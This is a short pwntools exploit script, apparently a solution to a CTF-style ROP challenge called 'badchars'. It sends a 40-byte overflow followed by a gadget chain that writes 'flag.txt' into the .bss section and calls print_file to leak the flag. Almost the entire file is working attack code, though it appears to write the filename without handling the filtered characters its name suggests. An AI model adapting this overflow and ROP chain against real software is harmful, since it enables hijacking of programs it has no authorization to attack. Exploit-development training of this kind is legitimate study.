from pwn import *

exe = './badchars'
elf = context.binary = ELF(exe)
context.log_level = 'debug'

bss = 0x601048
print_file = 0x400510
mov_ret = 0x400634  # mov QWORD PTR [r13+0x0],r12; ret
pop_r12_r13_r14_r15 = 0x40069c
pop_rdi = 0x4006a3

p = process() 

payload = flat(
    b'A' * 40,
    pop_r12_r13_r14_r15,
    b'flag.txt',
    bss,
    b'JUNKJUNK',
    b'JUNKJUNK',
    mov_ret,
)
payload += flat(
    pop_rdi,
    bss,
    print_file
)
p.sendafter(b'> ', payload)
p.interactive()

# Note: flat() treats
#       - int ex.0x601048 => 48 10 60 in payload
#       - bytes ex.b'\x00' + b'A' => 00 41 in payload